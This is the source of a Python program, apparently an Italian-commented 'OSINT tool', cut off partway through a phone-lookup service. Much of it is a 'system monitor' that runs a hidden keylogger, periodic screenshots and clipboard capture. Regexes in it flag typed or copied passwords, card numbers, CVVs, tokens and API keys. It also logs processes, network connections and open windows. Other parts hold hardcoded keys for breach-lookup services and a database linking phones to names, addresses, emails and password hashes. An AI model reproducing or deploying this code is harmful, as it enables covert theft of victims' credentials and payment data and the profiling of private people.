#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TILLU OSINT TOOL - COMPLETE ENHANCED VERSION (FIXED)
All features working: OSINT searches, System Monitor, IP Geolocation, Remote Consent
"""

import asyncio
import logging
import os
import re
import json
import time
import aiohttp
import socket
import ssl
import sqlite3
import threading
import shutil
from pathlib import Path
from datetime import datetime
from typing import Dict, Any, Optional, List
from functools import wraps

try:
    from dotenv import load_dotenv
except ImportError:
    def load_dotenv(*args, **kwargs):
        return False

try:
    from pystyle import Colors, Colorate, Center, System
    PYSTYLE_AVAILABLE = True
except ImportError:
    print("[!] PyStyle non installato, modalità fallback attiva")
    PYSTYLE_AVAILABLE = False
    
    class Colors:
        red = ""
        yellow = ""
        cyan = ""
        cyan_to_blue = ""
        blue = ""
        green = ""
        reset = ""
    
    class Colorate:
        @staticmethod
        def Horizontal(color, text):
            return text
        @staticmethod
        def Color(color, text):
            return text
    
    class Center:
        @staticmethod
        def XCenter(text):
            lines = text.split('\n')
            try:
                width = os.get_terminal_size().columns
            except:
                width = 80
            centered = '\n'.join(line.center(width) for line in lines)
            return centered
    
    class System:
        @staticmethod
        def Clear():
            os.system("cls" if os.name == "nt" else "clear")
        @staticmethod
        def Title(title):
            if os.name == "nt":
                os.system(f"title {title}")
            else:
                print(f"\033]0;{title}\007", end="")
        @staticmethod
        def Size(width, height):
            if os.name == "nt":
                os.system(f"mode con: cols={width} lines={height}")

STABLE_UI = os.getenv("TILLU_STABLE_UI", "1").strip().lower() not in {"0", "false", "no", "off"}

if STABLE_UI:
    class StableColorate:
        CYAN = "\033[96m"
        RED = "\033[91m"
        YELLOW = "\033[93m"
        GREEN = "\033[92m"
        BLUE = "\033[94m"
        RESET = "\033[0m"

        @staticmethod
        def Horizontal(color, text, *args, **kwargs):
            return f"{StableColorate.CYAN}{text}{StableColorate.RESET}"

        @staticmethod
        def Color(color, text, *args, **kwargs):
            if color == getattr(Colors, "red", None):
                ansi = StableColorate.RED
            elif color == getattr(Colors, "yellow", None):
                ansi = StableColorate.YELLOW
            elif color == getattr(Colors, "green", None):
                ansi = StableColorate.GREEN
            elif color == getattr(Colors, "blue", None):
                ansi = StableColorate.BLUE
            else:
                ansi = StableColorate.CYAN
            return f"{ansi}{text}{StableColorate.RESET}"

    Colorate = StableColorate

load_dotenv()

# ============================================================================
# LOGGER (must be early)
# ============================================================================
def setup_logger(name: str = "osint_tool", level=logging.INFO):
    log_dir = Path("logs")
    log_dir.mkdir(exist_ok=True)
    log_file = log_dir / f"osint_{datetime.now().strftime('%Y%m%d')}.log"
    
    formatter = logging.Formatter(
        '%(asctime)s - %(name)s - %(levelname)s - %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S'
    )
    
    file_handler = logging.FileHandler(log_file, encoding='utf-8')
    file_handler.setLevel(logging.DEBUG)
    file_handler.setFormatter(formatter)
    
    console_handler = logging.StreamHandler()
    console_handler.setLevel(logging.WARNING)
    console_handler.setFormatter(formatter)
    
    logger = logging.getLogger(name)
    logger.setLevel(level)
    logger.addHandler(file_handler)
    logger.addHandler(console_handler)
    
    return logger

logger = setup_logger()  # global logger

# ============================================================================
# VALIDATORI
# ============================================================================
class PhoneValidator:
    PHONE_PATTERN = re.compile(r'^\+?[1-9]\d{9,14}$')
    @classmethod
    def validate(cls, phone: str) -> bool:
        clean = cls.normalize(phone)
        return bool(cls.PHONE_PATTERN.match(clean))
    @classmethod
    def normalize(cls, phone: str) -> str:
        return ''.join(c for c in phone if c.isdigit())

class EmailValidator:
    EMAIL_PATTERN = re.compile(r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$')
    @classmethod
    def validate(cls, email: str) -> bool:
        return bool(cls.EMAIL_PATTERN.match(email.strip()))

class IPValidator:
    IPV4_PATTERN = re.compile(
        r'^(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}'
        r'(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)$'
    )
    @classmethod
    def validate(cls, ip: str) -> bool:
        return bool(cls.IPV4_PATTERN.match(ip.strip()))

# ============================================================================
# HTTP CLIENT
# ============================================================================
def rate_limit(min_interval: float = 1.0):
    def decorator(func):
        last_called = {}
        @wraps(func)
        async def wrapper(self, *args, **kwargs):
            key = id(self)
            now = time.time()
            if key in last_called:
                elapsed = now - last_called[key]
                if elapsed < min_interval:
                    await asyncio.sleep(min_interval - elapsed)
            result = await func(self, *args, **kwargs)
            last_called[key] = time.time()
            return result
        return wrapper
    return decorator

class HTTPClient:
    def __init__(self, timeout: int = 15, max_retries: int = 3):
        self.timeout = aiohttp.ClientTimeout(total=timeout)
        self.max_retries = max_retries
        self.session: Optional[aiohttp.ClientSession] = None
        self.logger = logging.getLogger("osint_tool")
    
    async def __aenter__(self):
        self.session = aiohttp.ClientSession(timeout=self.timeout)
        return self
    
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()
    
    @rate_limit(1.0)
    async def get(self, url: str, **kwargs) -> Dict[str, Any]:
        for attempt in range(self.max_retries):
            try:
                async with self.session.get(url, **kwargs) as response:
                    if response.status == 429:
                        wait = 2 ** attempt
                        self.logger.warning(f"Rate limit, attendo {wait}s")
                        await asyncio.sleep(wait)
                        continue
                    if response.status == 200:
                        return await response.json()
                    else:
                        self.logger.warning(f"Status {response.status} per {url}")
                        return {}
            except Exception as e:
                if attempt == self.max_retries - 1:
                    self.logger.error(f"Errore dopo {self.max_retries} tentativi: {e}")
                    return {}
                await asyncio.sleep(2 ** attempt)
        return {}
    
    @rate_limit(1.0)
    async def post(self, url: str, **kwargs) -> Dict[str, Any]:
        for attempt in range(self.max_retries):
            try:
                async with self.session.post(url, **kwargs) as response:
                    if response.status == 429:
                        wait = 2 ** attempt
                        await asyncio.sleep(wait)
                        continue
                    if response.status == 200:
                        return await response.json()
                    else:
                        return {}
            except Exception as e:
                if attempt == self.max_retries - 1:
                    return {}
                await asyncio.sleep(2 ** attempt)
        return {}

# ============================================================================
# CONFIGURATION & DATABASE
# ============================================================================
class Config:
    API_KEY_FILE = Path("leakosint_key.txt")
    DATABASE_FILE = Path("osint_database.db")
    DEFAULT_TIMEOUT = 15
    MAX_RETRIES = 3
    RATE_LIMIT_DELAY = 1.0
    
    def __init__(self):
        self._api_keys = {
            "numverify": os.getenv("NUMVERIFY_KEY", ""),
            "abstractapi": os.getenv("ABSTRACTAPI_KEY", ""),
            "ipqs": os.getenv("IPQS_KEY", ""),
            "pipl": os.getenv("PIPL_KEY", ""),
            "datahound": os.getenv("DATAHOUND_KEY", "ef8a6e58d8f1bc84485e2c57"),
            "ghosint": os.getenv("GHOSINT_KEY", "d383590c94f296ebc49f4acf9a4bde47"),
            "leakosint": self._load_leakosint_key(),
            "ofdata_inn": os.getenv("OFDATA_KEY", "DiC9ALodH5T12BfR"),
            "breachdirectory": os.getenv("BREACHDIRECTORY_KEY", ""),
            "dehashed": os.getenv("DEHASHED_KEY", ""),
            "snusbase": os.getenv("SNUSBASE_KEY", ""),
        }
        self._init_database()
    
    def _load_leakosint_key(self) -> str:
        try:
            if self.API_KEY_FILE.exists():
                key = self.API_KEY_FILE.read_text().strip()
                if key:
                    return key
        except Exception:
            pass
        return os.getenv("LEAKOSINT_KEY", "8527263287:FgdUVRaP")
    
    def _init_database(self):
        try:
            conn = sqlite3.connect(self.DATABASE_FILE)
            cursor = conn.cursor()
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS phone_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    phone TEXT UNIQUE,
                    email TEXT,
                    full_name TEXT,
                    address TEXT,
                    carrier TEXT,
                    country TEXT,
                    source TEXT,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS username_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    username TEXT,
                    platform TEXT,
                    url TEXT,
                    found INTEGER DEFAULT 1,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS email_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    email TEXT UNIQUE,
                    breaches TEXT,
                    password_hash TEXT,
                    source TEXT,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS domain_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    domain TEXT,
                    registrar TEXT,
                    ip_address TEXT,
                    subdomains TEXT,
                    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            conn.commit()
            conn.close()
            logger.debug(f"Database inizializzato: {self.DATABASE_FILE}")
        except Exception as e:
            logger.error(f"Errore inizializzazione database: {e}")
    
    def save_leakosint_key(self, key: str) -> bool:
        try:
            self.API_KEY_FILE.write_text(key)
            self._api_keys["leakosint"] = key
            return True
        except Exception:
            return False
    
    def get_api_key(self, service: str) -> str:
        return self._api_keys.get(service, "")
    
    def save_to_database(self, table: str, data: Dict[str, Any]) -> bool:
        try:
            conn = sqlite3.connect(self.DATABASE_FILE)
            cursor = conn.cursor()
            if table == "phone_data":
                cursor.execute('''
                    INSERT OR REPLACE INTO phone_data 
                    (phone, email, full_name, address, carrier, country, source)
                    VALUES (?, ?, ?, ?, ?, ?, ?)
                ''', (
                    data.get('phone'),
                    data.get('email'),
                    data.get('full_name'),
                    data.get('address'),
                    data.get('carrier'),
                    data.get('country'),
                    data.get('source')
                ))
            elif table == "username_data":
                cursor.execute('''
                    INSERT INTO username_data (username, platform, url, found)
                    VALUES (?, ?, ?, ?)
                ''', (
                    data.get('username'),
                    data.get('platform'),
                    data.get('url'),
                    data.get('found', 1)
                ))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"Errore salvataggio database {table}: {e}")
            return False
    
    def query_database(self, query_type: str, value: str) -> List[Dict[str, Any]]:
        try:
            conn = sqlite3.connect(self.DATABASE_FILE)
            conn.row_factory = sqlite3.Row
            cursor = conn.cursor()
            if query_type == "phone":
                cursor.execute('SELECT * FROM phone_data WHERE phone LIKE ?', (f'%{value}%',))
            elif query_type == "username":
                cursor.execute('SELECT * FROM username_data WHERE username = ?', (value,))
            elif query_type == "email":
                cursor.execute('SELECT * FROM email_data WHERE email = ?', (value,))
            results = [dict(row) for row in cursor.fetchall()]
            conn.close()
            return results
        except Exception as e:
            logger.error(f"Errore query database: {e}")
            return []

# ============================================================================
# SYSTEM MONITOR MODULE (ENHANCED)
# ============================================================================
class SystemMonitor:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("system_monitor")
        self.active = False
        self.keyboard_listener = None
        self.screenshot_thread = None
        self.clipboard_thread = None
        self.system_info_thread = None
        self.screenshot_enabled = True
        self.screenshot_interval = 30
        
        self.base_dir = Path("system_data")
        self.base_dir.mkdir(exist_ok=True)
        
        self.directories = {
            'screenshots': self.base_dir / "screenshots",
            'keystrokes': self.base_dir / "keystrokes", 
            'clipboard': self.base_dir / "clipboard",
            'system': self.base_dir / "system",
            'network': self.base_dir / "network",
            'applications': self.base_dir / "applications"
        }
        for d in self.directories.values():
            d.mkdir(exist_ok=True)
    
    def start_all_monitors(self, silent_mode=False, screenshot=False, screenshot_interval=30):
        if self.active:
            return False
        self.active = True
        self.screenshot_enabled = screenshot
        self.screenshot_interval = screenshot_interval
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.current_session = {
            'start_time': datetime.now().isoformat(),
            'keystrokes_file': self.directories['keystrokes'] / f"keys_{timestamp}.log",
            'clipboard_file': self.directories['clipboard'] / f"clip_{timestamp}.log",
            'system_file': self.directories['system'] / f"sys_{timestamp}.json",
            'network_file': self.directories['network'] / f"net_{timestamp}.json",
            'apps_file': self.directories['applications'] / f"apps_{timestamp}.log"
        }
        # Screenshot
        if self.screenshot_enabled:
            self.screenshot_thread = threading.Thread(target=self._screenshot_manager, args=(self.screenshot_interval,), daemon=True)
            self.screenshot_thread.start()
        # Keylogger
        threading.Thread(target=self._start_keylogger, daemon=True).start()
        # Clipboard
        self.clipboard_thread = threading.Thread(target=self._clipboard_monitor, daemon=True)
        self.clipboard_thread.start()
        # System info
        self.system_info_thread = threading.Thread(target=self._system_info_collector, daemon=True)
        self.system_info_thread.start()
        # Network monitor
        threading.Thread(target=self._network_monitor, daemon=True).start()
        # Application logger
        threading.Thread(target=self._application_logger, args=(60,), daemon=True).start()
        if not silent_mode:
            self.logger.info(f"System monitor avviato - Session: {timestamp}")
            self.logger.info(f"Data directory: {self.base_dir.absolute()}")
        return True
    
    def stop_all_monitors(self):
        self.active = False
        if self.keyboard_listener:
            self.keyboard_listener.stop()
        time.sleep(1)
        self.logger.info("System monitor fermato")
    
    def _screenshot_manager(self, interval):
        try:
            import mss
            import mss.tools
            has_mss = True
        except ImportError:
            has_mss = False
            self.logger.warning("MSS non installato, uso pyautogui")
        session_dir = self.directories['screenshots'] / datetime.now().strftime("%Y%m%d")
        session_dir.mkdir(exist_ok=True)
        screenshot_count = 0
        last_activity_time = time.time()
        while self.active:
            try:
                current_time = time.time()
                time_since_activity = current_time - last_activity_time
                if time_since_activity < 300:
                    current_interval = interval / 2
                else:
                    current_interval = interval * 2
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = session_dir / f"screen_{timestamp}_{screenshot_count:04d}.png"
                if has_mss:
                    with mss.MSS() as sct:   # FIXED: mss.MSS instead of mss.mss()
                        monitor = sct.monitors[1]
                        screenshot = sct.grab(monitor)
                        mss.tools.to_png(screenshot.rgb, screenshot.size, output=str(filename))
                else:
                    import pyautogui as pg
                    screenshot = pg.screenshot()
                    screenshot.save(filename)
                screenshot_count += 1
                if screenshot_count % 50 == 0:
                    self._compress_screenshots(session_dir)
                try:
                    import pyautogui as pg
                    mouse_pos = pg.position()
                    if hasattr(self, '_last_mouse_pos') and self._last_mouse_pos != mouse_pos:
                        last_activity_time = current_time
                    self._last_mouse_pos = mouse_pos
                except:
                    pass
                time.sleep(current_interval)
            except Exception as e:
                self.logger.error(f"Screenshot error: {e}")
                time.sleep(interval)
    
    def _compress_screenshots(self, directory):
        try:
            files = sorted(directory.glob("*.png"))
            if len(files) > 100:
                old_files = files[:-50]
                compress_dir = directory / "compressed"
                compress_dir.mkdir(exist_ok=True)
                for f in old_files:
                    dest = compress_dir / f.name
                    f.rename(dest)
                import zipfile
                zip_path = directory / f"compressed_{datetime.now().strftime('%Y%m%d_%H%M')}.zip"
                with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                    for file in compress_dir.glob("*"):
                        zipf.write(file, file.name)
                shutil.rmtree(compress_dir)
                self.logger.info(f"Screenshots compressi: {zip_path}")
        except Exception as e:
            self.logger.error(f"Compression error: {e}")
    
    def _start_keylogger(self):
        try:
            from pynput import keyboard
        except ImportError:
            self.logger.warning("Pynput non installato, keylogger disabilitato")
            return
        special_keys = {
            keyboard.Key.space: " ",
            keyboard.Key.enter: "\n[ENTER]\n",
            keyboard.Key.backspace: "[BACKSPACE]",
            keyboard.Key.tab: "[TAB]",
            keyboard.Key.shift: "[SHIFT]",
            keyboard.Key.ctrl_l: "[CTRL]",
            keyboard.Key.ctrl_r: "[CTRL-R]",
            keyboard.Key.alt_l: "[ALT]",
            keyboard.Key.alt_r: "[ALT-R]",
            keyboard.Key.cmd: "[WIN]",
            keyboard.Key.caps_lock: "[CAPS]",
            keyboard.Key.esc: "[ESC]",
        }
        buffer = []
        last_flush = time.time()
        sensitive_patterns = []
        patterns_file = self.base_dir / "sensitive_patterns.txt"
        if not patterns_file.exists():
            default_patterns = [
                r'password[:\s]*([^\s]+)',
                r'login[:\s]*([^\s]+)',
                r'user(name)?[:\s]*([^\s]+)',
                r'email[:\s]*([^\s@]+@[^\s@]+\.[^\s@]+)',
                r'card\s*#?\s*(\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4})',
                r'cvv\s*(\d{3,4})',
                r'expir(ation|y)\s*(\d{1,2}/\d{2,4})',
                r'secret[:\s]*([^\s]+)',
                r'token[:\s]*([^\s]+)',
                r'api[_\s]?key[:\s]*([^\s]+)',
                r'\b\d{3}[-.]?\d{3}[-.]?\d{3}\b',
                r'\b[A-Z]{6}\d{2}[A-Z]\d{2}[A-Z]\d{3}[A-Z]\b',
            ]
            patterns_file.write_text("\n".join(default_patterns))
        sensitive_patterns = [line.strip() for line in patterns_file.read_text().splitlines() if line.strip()]
        
        def on_press(key):
            if not self.active:
                return False
            try:
                char = None
                if key in special_keys:
                    char = special_keys[key]
                else:
                    try:
                        char = key.char
                    except AttributeError:
                        char = f"[{key}]"
                if char:
                    buffer.append(char)
                    current_time = time.time()
                    if len(buffer) >= 100 or (current_time - last_flush) >= 5:
                        self._flush_buffer(buffer.copy())
                        buffer.clear()
                if char and len(char) > 1:
                    text = ''.join(buffer[-20:] + [char])
                    for pattern in sensitive_patterns:
                        if re.search(pattern, text, re.IGNORECASE):
                            self._log_sensitive_data(pattern, text)
                            break
                return True
            except Exception as e:
                self.logger.error(f"Keylog error: {e}")
                return True
        
        def on_release(key):
            if key == keyboard.Key.f12:
                self.logger.warning("Emergency stop triggered (F12)")
                return False
            return True
        
        try:
            with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
                self.keyboard_listener = listener
                listener.join()
        except Exception as e:
            self.logger.error(f"Keylogger init error: {e}")
    
    def _flush_buffer(self, buffer):
        try:
            text = ''.join(buffer)
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(self.current_session['keystrokes_file'], 'a', encoding='utf-8') as f:
                f.write(f"\n[{timestamp}]\n")
                f.write(text)
                f.write("\n" + "-" * 50 + "\n")
            self._check_for_sensitive_data(text)
        except Exception as e:
            self.logger.error(f"Buffer flush error: {e}")
    
    def _check_for_sensitive_data(self, text):
        patterns = {
            'EMAIL': r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
            'PHONE': r'\b(?:\+?\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}\b',
            'URL': r'https?://(?:[-\w.]|(?:%[\da-fA-F]{2}))+',
            'IP': r'\b(?:\d{1,3}\.){3}\d{1,3}\b',
            'CREDIT_CARD': r'\b(?:\d{4}[-\s]?){3}\d{4}\b',
        }
        findings = []
        for label, pattern in patterns.items():
            matches = re.findall(pattern, text)
            if matches:
                findings.append((label, matches))
        if findings:
            sensitive_file = self.base_dir / "sensitive_findings.log"
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(sensitive_file, 'a', encoding='utf-8') as f:
                f.write(f"\n[{timestamp}] - Sensitive data found:\n")
                for label, matches in findings:
                    f.write(f"  {label}: {', '.join(matches[:3])}")
                    if len(matches) > 3:
                        f.write(f" ... and {len(matches)-3} more")
                    f.write("\n")
                f.write("-" * 60 + "\n")
    
    def _log_sensitive_data(self, pattern, text):
        sensitive_file = self.base_dir / "critical_findings.log"
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        with open(sensitive_file, 'a', encoding='utf-8') as f:
            f.write(f"\n[{timestamp}] - CRITICAL MATCH!\n")
            f.write(f"Pattern: {pattern}\n")
            f.write(f"Context: {text[-100:]}\n")
            f.write("-" * 60 + "\n")
    
    def _clipboard_monitor(self):
        try:
            import pyperclip
            has_pyperclip = True
        except ImportError:
            self.logger.warning("Pyperclip non installato, clipboard monitor disabilitato")
            return
        # On Linux, suggest installing xclip if error occurs later
        last_content = ""
        check_interval = 2
        clipboard_patterns = {
            'EMAIL': r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
            'PASSWORD': r'password[:\s]*([^\s]+)',
            'TOKEN': r'[A-Za-z0-9]{20,}',
            'API_KEY': r'(?:api[_-]?key|secret)[:\s]*([A-Za-z0-9]{20,})',
            'URL': r'https?://[^\s]+',
            'IP': r'\b(?:\d{1,3}\.){3}\d{1,3}\b',
            'PHONE': r'\b(?:\+?\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}\b',
        }
        while self.active and has_pyperclip:
            try:
                current_content = pyperclip.paste()
                if current_content and current_content != last_content:
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    analysis = {
                        'timestamp': timestamp,
                        'length': len(current_content),
                        'type': 'text',
                        'patterns_found': [],
                        'preview': current_content[:200] + ('...' if len(current_content) > 200 else '')
                    }
                    for label, pattern in clipboard_patterns.items():
                        if re.search(pattern, current_content, re.IGNORECASE):
                            analysis['patterns_found'].append(label)
                    if analysis['patterns_found'] or len(current_content) > 50:
                        with open(self.current_session['clipboard_file'], 'a', encoding='utf-8') as f:
                            f.write(json.dumps(analysis, ensure_ascii=False) + "\n")
                        if any(p in ['PASSWORD', 'API_KEY', 'TOKEN'] for p in analysis['patterns_found']):
                            critical_file = self.base_dir / "critical_clipboard.log"
                            with open(critical_file, 'a', encoding='utf-8') as f:
                                f.write(f"\n[{timestamp}] CRITICAL CLIPBOARD DATA:\n")
                                f.write(f"Type: {', '.join(analysis['patterns_found'])}\n")
                                f.write(f"Preview: {analysis['preview']}\n")
                                f.write("-" * 60 + "\n")
                    last_content = current_content
                time.sleep(check_interval)
            except Exception as e:
                self.logger.error(f"Clipboard error: {e}")
                # Provide helpful message for Linux users
                if "pyperclip" in str(e).lower() and os.name != 'nt':
                    self.logger.info("On Linux, install xclip: sudo apt install xclip")
                time.sleep(5)
    
    def _system_info_collector(self):
        import platform
        import psutil
        while self.active:
            try:
                info = {
                    'timestamp': datetime.now().isoformat(),
                    'system': self._get_system_info(),
                    'hardware': self._get_hardware_info(),
                    'users': self._get_user_info(),
                    'processes': self._get_process_info(),
                    'startup': self._get_startup_info(),
                }
                with open(self.current_session['system_file'], 'w', encoding='utf-8') as f:
                    json.dump(info, f, indent=2, ensure_ascii=False)
                time.sleep(300)
            except Exception as e:
                self.logger.error(f"System info error: {e}")
                time.sleep(60)
    
    def _get_system_info(self):
        import platform
        info = {
            'os': platform.system(),
            'os_version': platform.version(),
            'os_release': platform.release(),
            'architecture': platform.architecture(),
            'machine': platform.machine(),
            'processor': platform.processor(),
            'hostname': platform.node(),
            'python_version': platform.python_version(),
        }
        if os.name == 'nt':
            try:
                import winreg
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion")
                info['windows_product_name'] = winreg.QueryValueEx(key, "ProductName")[0]
                info['windows_build'] = winreg.QueryValueEx(key, "CurrentBuildNumber")[0]
                winreg.CloseKey(key)
            except:
                pass
        return info
    
    def _get_hardware_info(self):
        import psutil
        info = {
            'cpu': {
                'cores': psutil.cpu_count(logical=False),
                'logical_cores': psutil.cpu_count(logical=True),
                'frequency': psutil.cpu_freq().current if psutil.cpu_freq() else None,
            },
            'memory': {
                'total': f"{psutil.virtual_memory().total / (1024**3):.2f} GB",
                'available': f"{psutil.virtual_memory().available / (1024**3):.2f} GB",
                'percent': psutil.virtual_memory().percent,
            },
            'disks': [],
            'network': [],
        }
        for partition in psutil.disk_partitions():
            try:
                usage = psutil.disk_usage(partition.mountpoint)
                info['disks'].append({
                    'device': partition.device,
                    'mountpoint': partition.mountpoint,
                    'fstype': partition.fstype,
                    'total': f"{usage.total / (1024**3):.2f} GB",
                    'used': f"{usage.used / (1024**3):.2f} GB",
                    'free': f"{usage.free / (1024**3):.2f} GB",
                    'percent': usage.percent,
                })
            except:
                pass
        for name, addrs in psutil.net_if_addrs().items():
            interface_info = {'name': name, 'addresses': []}
            for addr in addrs:
                interface_info['addresses'].append({
                    'family': str(addr.family),
                    'address': addr.address,
                    'netmask': addr.netmask if hasattr(addr, 'netmask') else None,
                })
            info['network'].append(interface_info)
        return info
    
    def _get_user_info(self):
        import getpass
        import psutil
        users = []
        try:
            current_user = getpass.getuser()
            users.append({'username': current_user, 'home_directory': str(Path.home()), 'is_current': True})
        except:
            pass
        if os.name == 'nt':
            try:
                import winreg
                key_path = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList"
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path)
                i = 0
                while True:
                    try:
                        subkey_name = winreg.EnumKey(key, i)
                        subkey = winreg.OpenKey(key, subkey_name)
                        try:
                            profile_path = winreg.QueryValueEx(subkey, "ProfileImagePath")[0]
                            username = os.path.basename(profile_path)
                            users.append({
                                'username': username,
                                'profile_path': profile_path,
                                'sid': subkey_name,
                                'is_current': username == current_user,
                            })
                        except:
                            pass
                        winreg.CloseKey(subkey)
                        i += 1
                    except OSError:
                        break
                winreg.CloseKey(key)
            except:
                pass
        return users
    
    def _get_process_info(self):
        import psutil
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'username', 'cpu_percent', 'memory_percent']):
            try:
                processes.append(proc.info)
            except:
                pass
        return processes[:50]
    
    def _get_startup_info(self):
        startup_info = []
        if os.name == 'nt':
            startup_paths = [
                Path(os.getenv('APPDATA')) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup",
                Path(os.getenv('PROGRAMDATA')) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup",
            ]
            for path in startup_paths:
                if path.exists():
                    for item in path.iterdir():
                        if item.is_file():
                            startup_info.append({'name': item.name, 'path': str(item), 'type': 'startup_folder'})
        return startup_info
    
    def _network_monitor(self):
        import psutil
        while self.active:
            try:
                connections = []
                for conn in psutil.net_connections(kind='inet'):
                    try:
                        conn_info = {
                            'fd': conn.fd,
                            'family': str(conn.family),
                            'type': str(conn.type),
                            'laddr': f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else None,
                            'raddr': f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else None,
                            'status': conn.status,
                            'pid': conn.pid,
                        }
                        if conn.pid:
                            try:
                                proc = psutil.Process(conn.pid)
                                conn_info['process_name'] = proc.name()
                                conn_info['process_cmdline'] = ' '.join(proc.cmdline())
                            except:
                                pass
                        connections.append(conn_info)
                    except:
                        pass
                network_data = {
                    'timestamp': datetime.now().isoformat(),
                    'connections': connections,
                    'io_counters': psutil.net_io_counters(pernic=True),
                }
                with open(self.current_session['network_file'], 'w', encoding='utf-8') as f:
                    json.dump(network_data, f, indent=2, default=str)
                time.sleep(60)
            except Exception as e:
                self.logger.error(f"Network monitor error: {e}")
                time.sleep(30)
    
    def _application_logger(self, interval):
        import psutil
        active_windows = []
        while self.active:
            try:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                if os.name == 'nt':
                    try:
                        import win32gui
                        import win32process
                        def callback(hwnd, windows):
                            if win32gui.IsWindowVisible(hwnd):
                                window_text = win32gui.GetWindowText(hwnd)
                                if window_text:
                                    _, pid = win32process.GetWindowThreadProcessId(hwnd)
                                    try:
                                        proc = psutil.Process(pid)
                                        windows.append({
                                            'hwnd': hwnd,
                                            'title': window_text,
                                            'pid': pid,
                                            'process_name': proc.name(),
                                            'exe': proc.exe(),
                                        })
                                    except:
                                        windows.append({'hwnd': hwnd, 'title': window_text, 'pid': pid})
                        windows = []
                        win32gui.EnumWindows(callback, windows)
                        active_windows = windows
                    except:
                        pass
                active_apps = []
                for proc in psutil.process_iter(['pid', 'name', 'exe', 'create_time']):
                    try:
                        if proc.info['exe']:
                            active_apps.append(proc.info)
                    except:
                        pass
                with open(self.current_session['apps_file'], 'a', encoding='utf-8') as f:
                    f.write(f"\n[{timestamp}]\n")
                    f.write(f"Active applications: {len(active_apps)}\n")
                    f.write(f"Active windows: {len(active_windows)}\n")
                    if active_windows:
                        f.write("\nTop windows:\n")
                        for win in active_windows[:10]:
                            f.write(f"  - {win.get('title', 'N/A')} (PID: {win.get('pid', 'N/A')})\n")
                    f.write("-" * 60 + "\n")
                time.sleep(interval)
            except Exception as e:
                self.logger.error(f"App logger error: {e}")
                time.sleep(30)
    
    def get_stats(self):
        stats = {
            'active': self.active,
            'base_directory': str(self.base_dir.absolute()),
            'directories': {},
            'session': self.current_session if hasattr(self, 'current_session') else None,
        }
        for name, path in self.directories.items():
            if path.exists():
                files = list(path.glob("*"))
                stats['directories'][name] = {
                    'path': str(path),
                    'file_count': len(files),
                    'total_size': sum(f.stat().st_size for f in files if f.is_file()),
                }
        return stats

# ============================================================================
# OSINT SERVICES (Phone, Email, Username, Domain, Private DB)
# ============================================================================
class EmailFinderService:
    def __init__(self, config):
        self.config = config
        self.logger = logging.getLogger("osint_tool")
    
    async def search_by_phone(self, phone: str) -> Dict[str, Any]:
        result = {
            "status": "success",
            "phone": phone,
            "data": {
                "emails_found": [],
                "names_found": [],
                "addresses_found": [],
                "social_profiles": [],
                "carrier_info": {},
                "possible_emails": [],
                "sources": [],
                "private_database": False
            }
        }
        private_results = self.config.query_database("phone", phone)
        if private_results:
            result["data"]["private_database"] = True
            for entry in private_results:
                if entry.get("email"):
                    result["data"]["emails_found"].append(entry["email"])
                if entry.get("full_name"):
                    result["data"]["names_found"].append(entry["full_name"])
                if entry.get("address"):
                    result["data"]["addresses_found"].append(entry["address"])
                result["data"]["sources"].append(f"DB Privato: {entry.get('source', 'Unknown')}")
        async with HTTPClient(timeout=20) as client:
            try:
                numverify_key = self.config.get_api_key("numverify")
                if numverify_key:
                    data = await client.get(
                        "http://apilayer.net/api/validate",
                        params={"access_key": numverify_key, "number": phone, "format": 1}
                    )
                    if data and data.get("valid"):
                        result["data"]["carrier_info"] = {
                            "carrier": data.get("carrier", "N/A"),
                            "country": data.get("country_name", "N/A"),
                            "country_code": data.get("country_code", "N/A"),
